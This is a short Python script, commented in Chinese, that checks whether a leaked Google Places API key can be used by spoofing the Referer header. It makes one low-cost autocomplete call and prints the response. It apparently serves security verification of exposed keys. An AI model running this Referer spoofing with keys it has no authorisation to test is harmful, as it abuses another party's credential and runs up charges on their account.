#!/usr/bin/env python3
# 泄露 Google Places API Key 的 Referer 绕过验证（只读、低量计费调用）
import json,urllib.request,sys
KEY=sys.argv[1] if len(sys.argv)>1 else "AIza..."
REF=sys.argv[2] if len(sys.argv)>2 else "https://app.example.com/"
body=json.dumps({"input":"Buenos Aires"}).encode()
req=urllib.request.Request("https://places.googleapis.com/v1/places:autocomplete",data=body,
  headers={"Content-Type":"application/json","X-Goog-Api-Key":KEY,"Referer":REF})
try:
    r=urllib.request.urlopen(req,timeout=20); print(r.status, r.read()[:200])
except urllib.error.HTTPError as e:
    print(e.code, e.read()[:300])